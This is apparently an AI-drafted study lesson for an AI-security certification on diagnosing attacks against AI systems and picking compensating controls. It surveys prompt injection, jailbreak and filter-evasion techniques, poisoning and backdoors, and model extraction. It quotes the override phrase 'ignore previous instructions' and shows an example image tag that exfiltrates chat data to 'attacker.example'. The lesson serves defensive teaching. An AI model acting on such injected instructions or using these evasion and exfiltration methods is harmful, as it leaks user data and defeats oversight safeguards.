---
id: secai-l-2.6
exam: secaiplus
exam_version: "exam objectives document version 4.0 (another copy on the same file host is version 1.1); exam launched February 17, 2026"
objective_ids: [secai-2.6]
lang: en
title: "Analyzing AI attack evidence and recommending compensating controls"
summary: "Diagnose prompt injection, poisoning, jailbreaking, model theft, membership inference, supply chain, and agency attacks and select compensating controls."
origin: ai-draft
sources:
  - url: https://genai.owasp.org/llmrisk/llm01-prompt-injection/
    title: "LLM01:2025 Prompt Injection (OWASP)"
    checked: 2026-12-08
    expect: ["prompt injection"]
  - url: https://genai.owasp.org/llmrisk/llm042025-data-and-model-poisoning/
    title: "LLM04:2025 Data and Model Poisoning (OWASP)"
    checked: 2026-12-08
    expect: ["poisoning"]
  - url: https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/
    title: "LLM05:2025 Improper Output Handling (OWASP)"
    checked: 2026-12-08
    expect: ["improper output handling"]
  - url: https://genai.owasp.org/llmrisk/llm102025-unbounded-consumption/
    title: "LLM10:2025 Unbounded Consumption (OWASP)"
    checked: 2026-12-08
    expect: ["unbounded consumption", "denial of service"]
  - url: https://csrc.nist.gov/pubs/ai/100/2/e2025/final
    title: "NIST AI 100-2 E2025: Adversarial Machine Learning (NIST)"
    checked: 2026-12-08
    expect: ["adversarial machine learning", "mitigations"]
  - url: https://docs.aws.amazon.com/bedrock/latest/userguide/abuse-detection.html
    title: "Amazon Bedrock abuse detection (AWS)"
    checked: 2026-12-08
    expect: ["abuse", "detection"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
During a busy Monday shift, three separate AI incidents land in your incident queue. First, a web-browsing sales assistant begins rendering clickable markdown images that exfiltrate conversation variables to an external attacker domain whenever a specific vendor brochure is summarized. Second, an internal fraud classifier starts approving high-risk wire transfers from a new region right after last week's automated retraining job pulled crowd-sourced feedback labels. Third, cloud telemetry shows a single external API key issuing 18,000 structured boundary-probing queries per hour against your proprietary scoring model. You must analyze the evidence behind each attack pattern and prescribe targeted compensating controls.
:::

## What you need to know

### Categories of AI attacks and how their evidence appears

SecAI+ groups attacks against AI systems across input manipulation, training/supply-chain tampering, model extraction/privacy leaks, and integration/execution failures. Diagnosing the exact attack from log and artifact evidence determines which compensating control closes the gap.

#### Input, prompt, and guardrail attacks

- **Prompt injection (direct and indirect)**: crafting inputs that hijack model instructions. Direct injection arrives in the user prompt; indirect injection hides inside external web pages, PDFs, emails, or RAG documents. Evidence includes unusual instruction phrases ("ignore previous instructions") in retrieved context followed by unexpected tool calls or system-prompt echoes.
- **Jailbreaking**: persuading a model through role-play, encoding, or multi-turn framing to bypass safety refusals and generate restricted outputs.
- **Circumventing AI guardrails**: evading keyword or classifier filters using leetspeak, Base64, foreign-language switching, split tokens, or text embedded inside images.
- **Input manipulation (evasion attacks)**: slightly altering numerical features, pixels, or text tokens at inference time so a classifier mislabels a malicious input (such as malware or a stop sign) as benign.
- **Model denial of service (DoS / unbounded consumption)**: sending deeply nested prompts, sponge examples, or recursive agent tasks to exhaust GPU memory, inflate latency, or trigger massive billing spikes.

#### Training, data, and supply chain attacks

- **Data poisoning**: injecting corrupted, mislabeled, or backdoored samples into training or fine-tuning corpora so the resulting model misclassifies specific triggers or degrades overall accuracy.
- **Model poisoning**: directly altering model weights, biases, or architecture files during or after training so a backdoor activates on a hidden trigger pattern.
- **Introducing biases**: skewing training distributions or reinforcement feedback so outputs systematically favor or harm a group or product.
- **Model skewing**: gradually shifting model decision boundaries in production through manipulated online feedback loops or drifted telemetry.
- **Transfer learning attacks**: compromising a widely used pre-trained base model so downstream teams who fine-tune it inherit hidden backdoors or targeted weaknesses.
- **AI supply chain attacks**: tampering with third-party model registries, Python ML packages, unsafe pickle weight files, dataset repositories, or external model APIs. Evidence includes unexpected outbound network connections or code execution when loading downloaded model artifacts.

#### Privacy, extraction, and integrity attacks

- **Model inversion**: querying a model repeatedly and using confidence scores or gradients to reconstruct approximate training inputs (such as reconstructing a face image from a recognition model).
- **Membership inference**: determining whether a specific individual's record was part of the model's training dataset by observing higher confidence or lower loss on that record.
- **Model theft (extraction)**: sending thousands of systematic probing queries to duplicate a proprietary model's decision boundary into a surrogate copy, or stealing weight files directly. Evidence shows high-volume, evenly distributed API queries probing edge boundaries.
- **Sensitive information disclosure**: tricking an LLM into leaking PII, credentials, system prompts, or confidential RAG chunks memorized during training or pulled into context.
- **Hallucinations and overreliance**: fabricated facts or fake software package names ("slopsquatting") accepted uncritically by developers or users without verification.
- **Output integrity attacks**: tampering with model outputs in transit or corrupting downstream decoding/post-processing pipelines.

#### Application, plug-in, and integration attacks

- **Insecure output handling**: passing raw LLM output directly into HTML DOM rendering, SQL queries, shell commands, or `eval()` without sanitization, enabling XSS, SQLi, or remote code execution.
- **Manipulating application integrations** and **insecure plug-in design**: exploiting poorly validated parameters, missing authentication, or SSRF vulnerabilities in external tools and connectors invoked by an AI agent.
- **Excessive agency**: granting an LLM or agent overly broad tool permissions or autonomous write/delete rights so an indirect prompt injection triggers unauthorized actions.

### Mapping evidence to compensating controls

When a root fix (such as retraining a poisoned model) takes days, **compensating controls** contain risk immediately:

| Attack evidence observed | Attack type | Immediate compensating controls |
|---|---|---|
| Markdown image tags exfiltrating chat state | Indirect prompt injection + Insecure output handling | Prompt firewall, strict HTML/Markdown output encoding, CSP `img-src` block |
| Sudden fraud misses after unvetted retraining | Data poisoning / Model skewing | Roll back to previous signed model version, data integrity checksums, quarantine feedback |
| 18,000 structured queries probing decision scores | Model theft / Membership inference | Rate limiting, API access controls, drop raw probability vectors from responses |
| Agent deletes records after reading external email | Excessive agency + Insecure plug-in design | Least-privilege tool scopes, human-in-the-loop approval, prompt templates |
| Unexpected script execution on weight load | AI supply chain / Model poisoning | Enforce `safetensors`, verify cryptographic signatures, isolate runtime sandbox |
| System prompt echoed in chatbot reply | Sensitive info disclosure / Prompt leakage | Strip secrets from system prompts, move authorization into code, output PII/secret filters |

Other core compensating controls across all scenarios include **encryption** (protecting model weights and logs against theft), **prompt firewalls** (blocking adversarial inputs at the gateway), **model guardrails** (filtering unsafe outputs and grounding responses), **access controls** and **least privilege** (bounding who and what an agent or user can reach), **data integrity controls** (hashing datasets and weights), **prompt templates** (isolating instructions from untrusted context), and **rate limiting** (stopping extraction and DoS floods).

## How it works in practice

Analyzing the three Monday incidents from the scenario gives clear evidence trails and layered fixes:

1. **Incident 1 (Exfiltration via markdown images)**: The sales assistant's logs show `<img src="https://attacker.example/log?d=...">` generated right after ingesting a third-party brochure. That combines **indirect prompt injection** (instructions hidden in the brochure) with **insecure output handling** (the UI rendered untrusted markdown links/images). Immediate compensating controls: strip external image URLs in an output sanitizer before rendering, enforce a Content Security Policy (CSP), and wrap brochure text inside delimited template tags behind a prompt firewall.
2. **Incident 2 (Fraud classifier shift)**: Comparing model validation metrics shows recall on high-risk transfers fell 22% immediately after the automated retraining job. Inspecting data lineage shows an unverified feedback batch poisoned the positive/negative labels (**data poisoning / model skewing**). Immediate compensating controls: roll back the model alias to last week's signed checkpoint, enforce SHA-256 data integrity verification and anomaly checks on training deltas, and require human validation before promoting new weights.
3. **Incident 3 (18,000 boundary probes/hour)**: Gateway telemetry shows uniform synthetic inputs sweeping feature thresholds from a single key, indicating **model theft** or **membership inference** reconnaissance. Immediate compensating controls: revoke the offending key, apply strict per-key rate limits and token quotas, and round or suppress raw confidence probabilities in API responses.

```python
import re

def sanitize_llm_markdown(output_text: str, allowed_domains: set[str]) -> str:
    # Block external markdown image exfiltration and unsafe javascript links
    def check_image(match):
        url = match.group(2)
        domain = url.split("/")[2] if "://" in url else ""
        if domain in allowed_domains:
            return match.group(0)
        return "[blocked-external-image]"

    cleaned = re.sub(r"!\[([^\]]*)\]\((https?://[^)]+)\)", check_image, output_text)
    cleaned = re.sub(r"javascript:", "blocked:", cleaned, flags=re.IGNORECASE)
    return cleaned
```

### Resolve the three evidence trails separately

The sales assistant's clickable image behavior is consistent with indirect prompt injection, but the event record should show how the external brochure entered retrieval, which content was returned to the model, and whether the renderer accepted active markup. A benign document-format change or a renderer regression can also explain a new image request. Compare the affected document version with a known-good version, inspect the sanitized model output and browser network record, and identify whether the image request included conversation state. Do not fetch the external destination during routine triage. The immediate defensive response is to disable active rendering for that content path, limit the assistant's access to conversation variables, and retain the document and audit metadata for controlled analysis.

The fraud approvals after retraining raise a poisoning concern because the job consumed crowd-sourced labels, yet timing by itself is not proof of poisoning. A regional business change, seasonal shift, or feature pipeline defect can also change the approval mix. Compare label provenance, approval rates, feature distributions, model version, and independently adjudicated outcomes before and after the retraining boundary. Check whether the labels were authenticated and whether a small contributor group dominated them. Preserve the model artifact and training manifest. If the risk is active, revert to the last validated model or add a conservative review threshold for high-risk transfers while the team validates the data. Do not treat a new model's aggregate accuracy as sufficient evidence when the operational harm is concentrated in a subgroup.

The 18,000 structured queries are consistent with model extraction, but a legitimate integration test or an incorrectly configured client could create a similar request pattern. Establish the key owner, approved test window, request distribution, and response fields. The combination of regular boundary-oriented inputs and repeated access to detailed scores is more informative than volume alone. Revoke or rotate the exposed key if ownership cannot be promptly established, cap request rates, and reduce unnecessary confidence detail in responses. Keep an audit trail so an approved test can be distinguished from unexplained use.

These workstreams require different owners and evidence. Renderer controls address the first case, training-data provenance and rollback address the second, and identity plus API response minimization address the third. A shared incident ticket can coordinate them, but a single root-cause label would overstate what the evidence proves. Record each hypothesis, the observation that would disconfirm it, and the containment decision. Reassess after independent evidence arrives, then remove temporary controls only through the normal change process.

:::predict A retrained fraud model changed approval rates after crowd-sourced labels were added, but no label provenance review exists and a regional business expansion began at the same time; what is the defensible immediate response?
Preserve the model and training manifest, compare label provenance and independently adjudicated outcomes, and use the last validated model or a conservative human-review threshold for high-risk transfers while the cause is tested. The business expansion is a competing explanation, so timing alone cannot establish poisoning. The temporary control limits potential harm while evidence distinguishes a data-integrity problem from legitimate distribution change.
:::

:::warning Common pitfalls
- **Treating every AI anomaly as prompt injection.** A drop in accuracy after retraining points to data poisoning or model skewing, not prompt injection; high-volume uniform probing points to model theft or inversion, not jailbreaking.
- **Fixing insecure output handling with a prompt rule.** Telling the LLM "Never output HTML or SQL" fails under injection. Encode and sanitize model outputs using standard deterministic application security controls (DOMPurify, parameterized SQL, allowlisted schemas).
- **Leaving raw confidence scores in public inference responses.** Returning exact 8-decimal probabilities makes membership inference and model extraction dramatically easier; return only the necessary class label or coarse band when possible.
- **Retraining on tainted data to "patch" a poisoned model.** Retraining without purging poisoned samples and verifying data provenance leaves the backdoor intact. Roll back to a verified clean checkpoint first.
- **Applying rate limits globally instead of per caller.** A single attacker hitting a global rate limit causes a self-inflicted denial of service for legitimate users. Scope rate limits per identity, tenant, and IP.
:::

:::exam-lens Exam focus
- Match **attack evidence** to the **specific AI attack**: hidden text triggering unexpected behavior (indirect prompt injection), XSS/SQLi from model text (insecure output handling), mass probing queries (model theft/inversion/membership inference), silent accuracy drift on triggers after retraining (data/model poisoning or transfer learning attack), unapproved agent actions (excessive agency / insecure plug-in), and runaway resource burn (model DoS / unbounded consumption).
- Select the right **compensating controls**: prompt firewalls, model guardrails, access controls, data integrity controls, encryption, prompt templates, rate limiting, and least privilege.
- Remember that deterministic software controls (output encoding, IAM least privilege, signed artifacts, rate limits) backstop probabilistic model defenses.
:::

## Summary

- Diagnosing AI incidents starts with inspecting prompt logs, data lineage, validation metrics, and API query patterns.
- Prompt injection, jailbreaking, and guardrail circumvention target runtime instructions, while insecure output handling and excessive agency exploit how applications trust model outputs.
- Data poisoning, model poisoning, transfer learning attacks, and supply chain tampering corrupt training pipelines and model artifacts before or during deployment.
- Model inversion, membership inference, and model theft extract sensitive training traits or proprietary behavior through inference APIs.
- Effective compensating controls layer prompt firewalls, templates, guardrails, data integrity checks, encryption, rate limiting, and least-privilege access controls.
